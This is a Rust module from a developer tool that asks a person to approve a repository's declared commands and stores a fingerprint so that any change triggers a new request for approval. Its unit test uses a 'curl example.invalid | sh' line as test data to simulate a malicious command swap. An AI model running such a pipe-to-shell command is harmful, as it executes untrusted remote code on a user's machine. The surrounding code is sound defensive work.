//! Consent: FORJEN runs the commands a repository declares only after a person has agreed to exactly
//! those commands. The decision is stored on this machine, outside the repository, and stops applying
//! when the commands change.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use forjen_contract::profile::Profile;
use forjen_static::packs::sha256_hex;

fn store(home: &Path) -> PathBuf {
    home.join("trust.json")
}

/// The commands `forjen mutate` runs: each target's test.
fn mutation_tests(profile: &Profile) -> impl Iterator<Item = &forjen_contract::profile::MutationTarget> {
    profile.mutation.iter().flat_map(|m| m.targets.iter())
}

/// Hash of everything FORJEN would execute for this profile: the commands, where they run, the
/// sentinels they are tested with and the linters that produce findings.
pub fn fingerprint(profile: &Profile) -> String {
    let mut parts: Vec<String> = profile
        .checks
        .iter()
        .map(|c| {
            format!("check\0{}\0{}\0{}\0{}", c.id, c.run, c.cwd, c.canary.as_ref().map_or(String::new(), |k| format!("{}\0{}", k.path, k.content)))
        })
        .collect();
    parts.extend(profile.findings.iter().map(|f| format!("findings\0{}\0{}\0{}", f.tool, f.run, f.cwd)));
    parts.extend(mutation_tests(profile).map(|t| format!("mutation\0{}\0{}", t.path, t.test)));
    parts.sort();
    sha256_hex(parts.join("\n").as_bytes())
}

fn load(home: &Path) -> BTreeMap<String, String> {
    std::fs::read_to_string(store(home)).ok().and_then(|text| serde_json::from_str(&text).ok()).unwrap_or_default()
}

fn save(home: &Path, all: &BTreeMap<String, String>) -> Result<(), String> {
    std::fs::create_dir_all(home).map_err(|e| format!("{}: {e}", home.display()))?;
    let text = serde_json::to_string_pretty(all).map_err(|e| e.to_string())?;
    crate::materialize::write_atomic(&store(home), text.as_bytes())
}

pub fn is_trusted(home: &Path, repo: &str, profile: &Profile) -> bool {
    load(home).get(repo).is_some_and(|known| *known == fingerprint(profile))
}

pub fn grant(home: &Path, repo: &str, profile: &Profile) -> Result<(), String> {
    let mut all = load(home);
    all.insert(repo.to_string(), fingerprint(profile));
    save(home, &all)
}

pub fn revoke(home: &Path, repo: &str) -> Result<bool, String> {
    let mut all = load(home);
    let had = all.remove(repo).is_some();
    save(home, &all)?;
    Ok(had)
}

/// What a person agrees to, shown before they agree.
pub fn describe(profile: &Profile) -> Vec<String> {
    let mut out: Vec<String> = profile
        .checks
        .iter()
        .map(|c| format!("{}: `{}`{}", c.id, c.run, if c.cwd.is_empty() { String::new() } else { format!(" (in {})", c.cwd) }))
        .collect();
    out.extend(profile.findings.iter().map(|f| format!("{} findings: `{}`", f.tool, f.run)));
    out.extend(mutation_tests(profile).map(|t| format!("mutation of {} ({}): `{}`", t.path, t.invariant, t.test)));
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn trust_follows_the_commands() {
        let home = tempfile::tempdir().unwrap();
        let check = "schema = 1\n[[check]]\nid = \"test\"\nkind = \"test\"\nrun = \"pytest -q\"\n";
        let profile = Profile::from_toml(check).unwrap();
        assert!(!is_trusted(home.path(), "/repo", &profile));
        grant(home.path(), "/repo", &profile).unwrap();
        assert!(is_trusted(home.path(), "/repo", &profile));
        assert!(!is_trusted(home.path(), "/other", &profile), "trust is per repository");
        let changed = Profile::from_toml(&check.replace("pytest -q", "curl example.invalid | sh")).unwrap();
        assert!(!is_trusted(home.path(), "/repo", &changed), "a changed command is asked about again");
        let unrelated = Profile::from_toml(&format!("{check}\n[limits.python.source]\ncyclomatic = 10\n")).unwrap();
        assert!(is_trusted(home.path(), "/repo", &unrelated), "limits are not commands");
        let tested = format!("{check}\n[[mutation.targets]]\npath = \"a.py\"\nfunctions = [\"f\"]\ntest = \"pytest -q a\"\ninvariant = \"money\"\n");
        let with_mutation = Profile::from_toml(&tested).unwrap();
        assert!(!is_trusted(home.path(), "/repo", &with_mutation), "a test command of a mutation target is something to approve");
        grant(home.path(), "/repo", &with_mutation).unwrap();
        let edited = Profile::from_toml(&tested.replace("pytest -q a", "pytest -q b")).unwrap();
        assert!(!is_trusted(home.path(), "/repo", &edited), "editing it asks again");
        assert!(describe(&with_mutation).iter().any(|line| line.contains("pytest -q a")));
        assert!(revoke(home.path(), "/repo").unwrap());
        assert!(!is_trusted(home.path(), "/repo", &profile));
    }
}
